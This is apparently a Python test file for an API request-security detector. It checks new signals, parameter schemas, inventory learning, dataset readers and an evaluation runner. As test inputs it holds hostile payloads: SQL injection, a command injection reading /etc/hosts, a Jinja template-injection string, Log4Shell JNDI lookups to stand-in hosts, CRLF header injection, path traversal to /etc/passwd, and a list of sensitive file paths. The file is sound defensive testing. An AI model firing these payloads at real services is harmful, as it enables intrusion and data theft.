"""Tests for Phase 26: the dataset readers, the learned inventory, the new request checks and the evaluation runner.
Small files written here stand in for the datasets, so these tests need no download."""
import io
import json
import os
import tempfile
import zipfile
from contextlib import redirect_stdout
from pathlib import Path

failures = []
passed = 0


def check(name, ok, detail=""):
    global passed
    print(f"{'ok  ' if ok else 'FAIL'} {name} {detail}")
    passed += bool(ok)
    if not ok:
        failures.append(name)


from app.apisec import datasets, evaluate, learn
from app.apisec.inventory import load_inventory
from app.apisec.probe import fits, probe as probing
from app.apisec.records import ApiRecord
from app.security_modules.registry import API_REGISTRY
from app.security_modules.utils import load_data
from app.signals import API_SIGNALS

CONFIG = load_data("apisec.json")
NONE = load_inventory({"endpoints": []})


def probe(inventory=NONE, **fields):
    record = {"client_ip": "198.51.100.1", "method": "GET", "path": "/api/v1/search", "status": 200, "user_agent": "Mozilla/5.0", **fields}
    return probing(ApiRecord(**record), inventory, CONFIG).counts


# ---------- 1. the new request checks ----------
check("46 API signals now: the four new ones belong to api_request",
      len(API_SIGNALS) == 46 and all(API_SIGNALS[name].module == "api_request" for name in
                                     ("api.line_break_injection", "api.serialized_object", "api.parameter_mismatch", "api.sensitive_file")))
check("a stacked SELECT after a quote is SQL injection", probe(query="country=';SELECT%20*%20FROM%20shippers%20limit%2041--").get("sql") == 1)
check("'; select the size' in free text is not", "sql" not in probe(query="note=red+shoes%3B+select+the+size"))
check("error-based SQL injection with updatexml(...user()) is SQL injection",
      probe(query="list[fullordering]=updatexml(1,concat(1,user()),1)").get("sql") == 1)
check("a phone named 'CAT S62' in a user agent is not command injection", "command" not in probe(user_agent="Mozilla/5.0 (Linux; Android 10; CAT S62 Pro)"))
check("'; cat /etc/hosts' still is", probe(query="host=8.8.8.8;cat%20/etc/hosts").get("command") == 1)
check("a ten-digit ISBN is a number, not an internal address", "internal_address" not in probe(query="isbn=8822240693&oclc=29745915"))
check("a bare number that happens to equal 127.0.0.1 is still a number", "internal_address" not in probe(query="id=2130706433"))
check("a decimal host inside a URL still is", probe(query="next=http://2130706433/admin").get("internal_address") == 1)
check("a Jinja template reaching __globals__ is code injection",
      probe(path="/greet/%7B%7Bget_flashed_messages.__globals__.__builtins__.print('x')%7D%7D").get("command") == 1)
check("a pickled Python object in a cookie is a serialized object", probe(headers={"Cookie": "username=gASVyQAAAAAAAACMCGJ1aWx0aW5zlIwEZXZh"}).get("serialized") == 1)
check("a Java serialized object in a parameter too", probe(query="state=rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA").get("serialized") == 1)
check("an ordinary session cookie is not", "serialized" not in probe(headers={"Cookie": "session=d5222950-e688-4e3d-a357-4fac35041b42"}))
check("Log4Shell in any header, not only the user agent", probe(headers={"Sec-Fetch-Site": "none${jndi:ldap://x.example/a}"}).get("jndi") == 1)
check("an encoded line break in a parameter is a line-break injection (log forging)", probe(query="val=10880%0ASET%20TOKEN:%20abc").get("crlf") == 1)
check("a line break in a header value too", probe(headers={"X-Note": "a\r\nSet-Cookie: x=1"}).get("crlf") == 1)
check("a plain query has none", "crlf" not in probe(query="q=red+shoes&limit=20"))
check("an encoded line break in a header (not decoded by the query parser) too", probe(headers={"X-Forwarded-Host": "a.example%0d%0aSet-Cookie:x=1"}).get("crlf") == 1)
for path in ["/shop/images.BAK", "/asf-logo.gif~", "/.git/config", "/app/WEB-INF/web.xml", "/.env"]:
    check(f"{path} is a sensitive file", probe(path=path).get("sensitive_file") == 1)
for path in ["/api/v1/users/7", "/backup.html", "/catalog/old-books"]:
    check(f"{path} is not", "sensitive_file" not in probe(path=path))
key = '{"api_key": "dm-Um3uJUX925fmhgvUEmhOPQm7Bx0QPJD_WQl6dR94"}'
check("a key in the answer of an unknown sign-in path is not a leak (token paths answer with keys)",
      "secret" not in probe(path="/bookstore/signin", response={"sample": key}))
check("the same key from an ordinary path is", probe(path="/bookstore/books", response={"sample": key}).get("secret") == 1)

# ---------- 2. parameter schemas ----------
schema = {"id": {"type": "int", "max": 4}, "name": {"type": "word", "max": 20}, "note": {"type": "text", "max": 30}}
rules = {**CONFIG}
check("a value of the declared type fits", fits("id", "42", schema, rules) and fits("name", "Jam%F3n+Ib%E9rico", schema, rules))
check("letters in an int, an unknown name, or a value far too long do not",
      not fits("id", "2/", schema, rules) and not fits("color", "red", schema, rules) and not fits("name", "x" * 40, schema, rules))
check("quotes or angle brackets break the text type", not fits("note", "<b>hi</b>", schema, rules) and fits("note", "nice, thanks", schema, rules))
shop = load_inventory({"endpoints": [{"method": ["GET", "POST"], "path": "/shop/add.jsp", "params": schema}]})
check("a query that fits raises nothing", "parameter_mismatch" not in probe(shop, path="/shop/add.jsp", query="id=7&name=Ham"))
check("a tampered query value is a parameter mismatch", probe(shop, path="/shop/add.jsp", query="id=7a&name=Ham").get("parameter_mismatch") == 1)
check("form fields in a POST body are checked too", probe(shop, method="POST", path="/shop/add.jsp", body="id=7&name=Ham&admin=1").get("parameter_mismatch") == 1)
check("an endpoint without a schema checks no parameters",
      "parameter_mismatch" not in probe(load_inventory({"endpoints": [{"method": ["GET"], "path": "/shop/add.jsp"}]}), path="/shop/add.jsp", query="x=<>"))

# ---------- 3. learning an inventory ----------
check("numbers, long hex and UUIDs become path parameters",
      learn.template("/users/1001/orders/7") == "/users/{id}/orders/{id2}" and learn.template("/files/9f8e7d6c5b4a39281706") == "/files/{id}"
      and learn.template("/v2/catalog") == "/v2/catalog")
check("the narrowest type that fits every value", [learn.narrowest(v) for v in (["1", "22"], ["1", "2.5"], ["Ham", "Jam Ib"], ["a, b; c"])] == ["int", "number", "word", "any"])
learned = learn.learn([("GET", "/shop/add.jsp", "id=1&name=Ham", ""), ("POST", "/shop/add.jsp", "", "id=22&name=Cheese+Board"),
                       ("GET", "/users/12", "", ""), ("GET", "/users/me", "", "")], "test")
paths = [item["path"] for item in learned["endpoints"]]
add = next(item for item in learned["endpoints"] if item["path"] == "/shop/add.jsp")
check("learned: fixed paths before templates, methods merged, types and longest values kept",
      paths.index("/users/me") < paths.index("/users/{id}") and add["method"] == ["GET", "POST"]
      and add["params"] == {"id": {"type": "int", "max": 2}, "name": {"type": "word", "max": 12}})
check("a learned {id} path is an object endpoint", next(item for item in learned["endpoints"] if item["path"] == "/users/{id}").get("object") == "id")

# ---------- 4. the readers ----------
folder = Path(tempfile.mkdtemp(prefix="p26-"))
atrdf_items = [
    {"request": {"headers": {"User-Agent": "Mozilla/5.0", "Cookie": "a=1"}, "method": "GET", "url": "http://127.0.0.1:5000/greet/Ann", "body": ""},
     "response": {"status_code": 200, "body": "hello"}},
    {"request": {"headers": {"User-Agent": "Mozilla/5.0"}, "method": "GET", "url": "http://127.0.0.1:5000/login?u=a%27%20or%20%271%27=%271", "body": "",
                 "Attack_Tag": "SQL Injection"}, "response": {"status_code": 401, "body": "{\"error\": \"Access denied\"}"}},
    {"request": {"headers": {"User-Agent": "Mozilla/5.0", "Set-Cookie": "x" * 3000 + "${jndi:ldap://e.example/a}"}, "method": "POST",
                 "url": "http://127.0.0.1:5000/forgot", "body": "{\"email\": \"a@b.c\"}", "Attack_Tag": "LOG4J"},
     "response": {"status_code": 200, "body": "ok"}},
]
(folder / "atrdf").mkdir()
(folder / "atrdf" / "dataset_9_train.json").write_text(json.dumps(atrdf_items, indent=1))
read = list(datasets.atrdf(str(folder / "atrdf")))
check("ATRDF: three samples, labels and kinds from Attack_Tag", [(s.attack, s.kind) for s in read] == [(False, "benign"), (True, "SQL Injection"), (True, "LOG4J")])
check("ATRDF: URL split into path and query, JSON body parsed, status from the response",
      read[1].record["path"] == "/login" and read[1].record["query"].startswith("u=a") and read[2].record["body"] == {"email": "a@b.c"} and read[1].record["status"] == 401)
check("a long header keeps both ends, so the Log4J string at the end survives",
      len(read[2].record["headers"]["Set-Cookie"]) <= 2048 and read[2].record["headers"]["Set-Cookie"].endswith("${jndi:ldap://e.example/a}"))
check("every ATRDF sample is accepted by the record limits", all(ApiRecord(**s.record) for s in read))
check("the JSON array reader works across small chunks", len(list(datasets.iter_json_array(folder / "atrdf" / "dataset_9_train.json", chunk=50))) == 3)

(folder / "csic").mkdir()
normal = "GET http://localhost:8080/shop/index.jsp HTTP/1.1\nUser-Agent: Mozilla/5.0\nHost: localhost:8080\n\n\n" \
         "POST http://localhost:8080/shop/add.jsp HTTP/1.1\nUser-Agent: Mozilla/5.0\nContent-Type: application/x-www-form-urlencoded\nContent-Length: 13\n\nid=2&name=Ham\n\n"
anomalous = "GET http://localhost:8080/shop/add.jsp?id=2%27+OR+%271%27%3D%271 HTTP/1.1\nUser-Agent: Mozilla/5.0\n\n\n"
(folder / "csic" / "normalTrafficTest.txt").write_text(normal, encoding="latin-1")
(folder / "csic" / "anomalousTrafficTest.txt").write_text(anomalous, encoding="latin-1")
(folder / "csic" / "normalTrafficTraining.txt").write_text(normal, encoding="latin-1")
read = list(datasets.csic(str(folder / "csic")))
check("CSIC: two normal and one anomalous request, the POST body read", [(s.attack, s.record["method"]) for s in read] == [(False, "GET"), (False, "POST"), (True, "GET")]
      and read[1].record["body"] == "id=2&name=Ham")
learned_csic = learn.learn(learn.from_csic(str(folder / "csic")), "test")
check("an inventory is learned from the CSIC training file", {item["path"] for item in learned_csic["endpoints"]} == {"/shop/index.jsp", "/shop/add.jsp"})

rba_csv = ("index,Login Timestamp,User ID,Round-Trip Time [ms],IP Address,Country,Region,City,ASN,User Agent String,Browser Name and Version,"
           "OS Name and Version,Device Type,Login Successful,Is Attack IP,Is Account Takeover\n"
           "0,2020-02-03 12:43:30.772,-43,,10.0.65.171,NO,-,-,29695,Mozilla/5.0,Firefox,iOS,mobile,False,True,False\n"
           "1,2020-02-03 12:43:43.549,77,,81.167.144.58,NO,-,-,29695,Mozilla/5.0,Chrome,Android,mobile,True,False,True\n")
with zipfile.ZipFile(folder / "rba-dataset.zip", "w") as archive:
    archive.writestr("README.md", "readme")
    archive.writestr("rba-dataset.csv", rba_csv)
read = list(datasets.rba(str(folder / "rba-dataset.zip")))
check("RBA (from the zip): a failed login is POST /login answered 401, a successful one 200",
      [(s.record["status"], s.record["body"]["username"]) for s in read] == [(401, "u-43"), (200, "u77")])
check("RBA: the attack label is the address flag; account takeover is a kind", [(s.attack, s.kind) for s in read] == [(True, "attack_ip"), (False, "account_takeover")])
check("RBA: the login time becomes epoch seconds", ApiRecord(**read[0].record).epoch() == 1580733810.772)

robot_lines = '{\n"a1":{"referrer":"-","method":"GET","resource":"/Record/abc","response":"200","ip":"66.249.34457","useragent":"Mozilla/5.0 (compatible; Googlebot/2.1)","timestamp":"2018-02-28T22:00:01.000Z"},\n' \
              '"a2":{"referrer":"http://x.example/","method":"GET","resource":"/Search?q=books","response":"200","ip":"85.1.12345","useragent":"Mozilla/5.0 (Windows NT 10.0)","timestamp":"2018-02-28T22:00:02.000Z"},\n'
(folder / "public_v2.json").write_text(robot_lines)
read = list(datasets.robots(str(folder / "public_v2.json")))
check("robots: one sample per log line; a declared crawler is the stand-in label",
      [(s.attack, s.kind, s.client) for s in read] == [(True, "declared_crawler", "66.249.34457"), (False, "browser_agent", "85.1.12345")])
check("robots: the query is split from the resource and the referrer kept", read[1].record["query"] == "q=books" and read[1].record["headers"]["referer"] == "http://x.example/")

srbh_csv = ("timestamp,src_ip,request_http_method,request_http_request,request_user_agent,request_body,response_http_status_code,"
            "000 - Normal,126 - Path Traversal,66 - SQL Injection\n"
            "17/Jul/2020:12:23:34 +0100,172.26.0.1,GET,/blog/,Mozilla/5.0,,200,1,0,0\n"
            "17/Jul/2020:12:23:35 +0100,172.26.0.1,GET,/x.php?id=1%27+or+1=1--+&f=../../etc/passwd,sqlmap/1.8,,404,0,1,1\n"
            "17/Jul/2020:12:23:36 +0100,172.26.0.1,GET,/unlabelled,Mozilla/5.0,,200,0,0,0\n")
(folder / "srbh.csv").write_text(srbh_csv)
read = list(datasets.srbh(str(folder / "srbh.csv")))
check("SR-BH: a row without any class is left out, not counted as normal", len(read) == 2)
check("SR-BH: a row with several classes counts under the most specific one (SQL before path traversal)",
      [(s.attack, s.kind) for s in read] == [(False, "benign"), (True, "66 - SQL Injection")] and read[1].record["status"] == 404)

# ---------- 5. the evaluation runner ----------
os.environ["EVAL_DIR"] = str(folder / "eval")
audit_before = os.environ.get("AUDIT_DB_FILE")
out = io.StringIO()
with redirect_stdout(out):
    report = evaluate.run_one("atrdf", str(folder / "atrdf"), None, "test")
check("ATRDF run: 3 requests judged, both attacks raised, the normal one allowed",
      report["judged"] == 3 and report["raised"]["tp"] == 2 and report["raised"]["fp"] == 0 and report["raised"]["tn"] == 1, str(report["raised"]))
check("per class: SQL injection and Log4J raised", report["per_kind"]["SQL Injection"]["raised"] == 1 and report["per_kind"]["LOG4J"]["raised"] == 1)
check("the signals behind the hits are named", "api.jndi_lookup" in report["signals_on_hits"] and "api.sql_injection" in report["signals_on_hits"])
saved = (folder / "eval" / "apisec" / "atrdf-test.json").read_text()
check("the saved result holds counts and signal names, no request content",
      not any(text in saved for text in ("greet", "jndi:ldap", "a@b.c", "Access denied", "atrdf-dataset")))
check("the run used a throw-away audit log and put the real setting back afterwards", os.environ.get("AUDIT_DB_FILE") == audit_before)

with redirect_stdout(io.StringIO()):
    csic_report = evaluate.run_one("csic", str(folder / "csic"), None, "plain")
    learned_path = folder / "eval" / "apisec" / "csic-inventory.json"
    learned_path.write_text(json.dumps(learned_csic))
    csic_learned = evaluate.run_one("csic", str(folder / "csic"), None, "learned", str(learned_path))
check("CSIC run: the injection is raised and the normal requests are not", csic_report["raised"]["tp"] == 1 and csic_report["raised"]["fp"] == 0)
check("with a learned inventory the same normal requests still pass", csic_learned["raised"]["fp"] == 0 and csic_learned["inventory"] == "csic-inventory.json")

with redirect_stdout(io.StringIO()):
    rba_report = evaluate.run_one("rba", str(folder / "rba-dataset.zip"), None, "test")
check("RBA run is client level: two addresses judged", rba_report["level"] == "client" and rba_report["judged"] == 2)
same_ip = rba_csv + "2,2020-02-03 12:44:00.000,-43,,10.0.65.171,NO,-,-,29695,Mozilla/5.0,Firefox,iOS,mobile,True,False,False\n"
with zipfile.ZipFile(folder / "rba2.zip", "w") as archive:
    archive.writestr("rba-dataset.csv", same_ip)
with redirect_stdout(io.StringIO()):
    labelled = evaluate.judge("rba", str(folder / "rba2.zip"), None, progress=lambda *_: None)
    skipped_run = evaluate.run_one("rba", str(folder / "rba2.zip"), None, "skip", skip=2)
check("a client stays an attacker once any of its samples is labelled attack", labelled["labels"]["10.0.65.171"][0] is True)
check("--skip leaves out the first samples (here: 2 of 3, one client left)", skipped_run["samples"] == 1 and skipped_run["judged"] == 1 and skipped_run["skip"] == 2)

run = {"dataset": "x", "level": "client", "samples": 4, "skipped": {}, "seconds": 0.1,
       "outcome": {"a": {"action": "QUARANTINE", "risk": 0.9, "signals": {"api.rate_burst"}}, "b": {"action": "ALERT", "risk": 0.3, "signals": {"api.scripted_agent"}},
                   "c": {"action": "ALLOW", "risk": 0.0, "signals": set()}, "d": {"action": "ALLOW", "risk": 0.1, "signals": set()}},
       "labels": {"a": (True, "bot"), "b": (False, "benign"), "c": (True, "bot"), "d": (False, "benign")}}
measured = evaluate.measure(run)
check("measure: raised counts an ALERT, acted does not", measured["raised"]["tp"] == 1 and measured["raised"]["fp"] == 1 and measured["acted"]["fp"] == 0)
check("measure: per-class rates, AUC and the signals behind false alarms",
      measured["per_kind"]["bot"]["raised_rate"] == 0.5 and measured["auc"] == 0.5 and measured["signals_on_false_alarms"] == {"api.scripted_agent": 1})
check("measure: rates carry 95 % Wilson intervals", measured["raised"]["recall_ci"] is not None and len(measured["raised"]["recall_ci"]) == 2)
skipped = {"dataset": "x", "level": "request", "samples": 0, "skipped": {}, "seconds": 0, "outcome": {}, "labels": {}}
check("an empty run does not crash", evaluate.measure(skipped)["judged"] == 0)

with redirect_stdout(out := io.StringIO()):
    evaluate.compare(str(folder / "eval" / "apisec" / "csic-plain.json"), str(folder / "eval" / "apisec" / "csic-learned.json"))
with redirect_stdout(listed := io.StringIO()):
    evaluate.main(["list"])
check("list shows the saved results and passes over other files in the folder (a learned inventory)",
      "csic-plain.json" in listed.getvalue() and "csic-inventory" not in listed.getvalue())
check("compare prints both results side by side", "csic-plain" in out.getvalue() and "raised recall" in out.getvalue())
with redirect_stdout(io.StringIO()):
    try:
        evaluate.run_one("srbh", str(folder / "missing.csv"), None, None)
        check("a missing dataset stops with a clear message", False)
    except SystemExit as stop:
        check("a missing dataset stops with a clear message", "not found" in str(stop))

print(f"\nPassed: {passed}   Failed: {len(failures)}")
if failures:
    print("FAILED:", failures)
    raise SystemExit(1)
